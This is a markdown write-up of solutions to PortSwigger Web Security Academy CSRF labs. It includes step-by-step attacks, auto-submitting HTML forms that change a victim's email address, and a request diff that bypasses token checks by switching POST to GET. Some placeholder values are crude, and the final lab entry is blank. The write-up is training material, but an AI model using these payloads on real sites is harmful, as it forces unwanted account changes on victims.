<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/csrf/lab-no-defenses):<br>CSRF vulnerability with no defenses

</summary>

- Solution

    1. Identify a functionality that can be triggered `/change-email` looks vulnerable.
    2. Export request to [https://tools.nakanosec.com/csrf/](https://tools.nakanosec.com/csrf/).
        ```html
        <html>
            <body>
                <form method="POST" action="https://0af700fc04e3d9c18277cefb001400fb.web-security-academy.net/my-account/change-email">
                    <input type="hidden" name="email" value="meow@meow.meow"/>
                    <input type="submit" value="Submit">
                    <script>
                    document.forms[0].submit();
                    </script>
                </form>
            </body>
            <html>
        ```
        JavaScript is added to cause the *submit* button to be pressed automatically.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method):<br>CSRF where token validation depends on request method

</summary>

- Solution

    1. Think of an action that the victim would not want to do by accident. `/change-email` would be one of that.
    2. **D**uplicate the POST request of `/change-email` and then change the method from *POST* to *GET*. Notice the request structure changes accordingly.
        ```diff
        --- POSTrequest.txt       2024-11-08 02:38:52
        +++ GETrequest.txt        2024-11-08 02:43:41
        @@ -1,10 +1,10 @@
        -POST https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account/change-email HTTP/2.0
        +GET https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account/change-email?email=fuck%40you.taha&csrf=fuck HTTP/2.0
         user-agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0
         accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
         accept-language: en-US,en;q=0.5
         accept-encoding: gzip, deflate, br, zstd
         content-type: application/x-www-form-urlencoded
        -content-length: 59
        +content-length: 0
         origin: https://0ade007003060670815ca228002e0017.web-security-academy.net
         referer: https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account?id=wiener
         cookie: session=EgpluRHe7PaskInbNTZIz7lIHmL4WLI8
        \ No newline at end of file
        @@ -16,4 +16,3 @@
         priority: u=0, i
         te: trailers

        -email=fuck%40you.taha&csrf=GpriFZmJJnE0GTySsTN3OWtxq70qc0CJ
        \ No newline at end of file
        ```
    3. When **r**eplaying the *GET* request with the changed csrf, the status code of the response is `302 FOUND`.
    4. E**x4**port the raw_request to a file and create a poc at [https://tools.nakanosec.com/csrf/](https://tools.nakanosec.com/csrf/).
    5. Make sure to add an auto-submit script.
        ```javascript
        document.forms[0].submit();
        ```
    6. Finally the payload.
        ```html
        <html>
            <body>
                <form method="GET" action="https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account/change-email?email=sex@you.taha&csrf=sex">
                    <input type="hidden" name="email" value="sex@you.taha"/>
                    <input type="hidden" name="csrf" value="sex"/>
                    <input type="submit" value="Submit">
                    <script>
                    document.forms[0].submit();
                    </script>
                </form>
            </body>
            <html>
        ```
    Note: make sure you play with the email addresses in the lab because sometimes the payload doesn't work if it's your own or vice versa.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present):<br>CSRF where token validation depends on token being present

</summary>

- Solution

    1. Log in as `wiener:peter`.
    2. Delete the csrf token and test if request valid.
    3. Go to online csrf poc site and make adjustments and correct any mistakes. Usually incorrect url, %40 has to be @ and auto-submit script.
    4. Deliver payload to victim.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session):<br>CSRF where token is not tied to user session

</summary>

- Solution

    1. Log in as `carlos:montoya`.
    2. **I**ntercept on, and press `change-email` with a random email as input.
    3. Copy the generated *csrf* from carlos and **X** kill the flow.
    4. Log out of `calors:montoya` and log in as `wiener:peter`.
    5. Export **x4** the raw http request to a file and generate a csrf POC, with the one obtained from `carlos:montoya`.
    6. Store and deliver exploit to victim. Lab is solved suggesting that the csrf token is not tied to the user session.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain):<br>SameSite Strict bypass via sibling domain (Pro)

</summary>

******

</details>
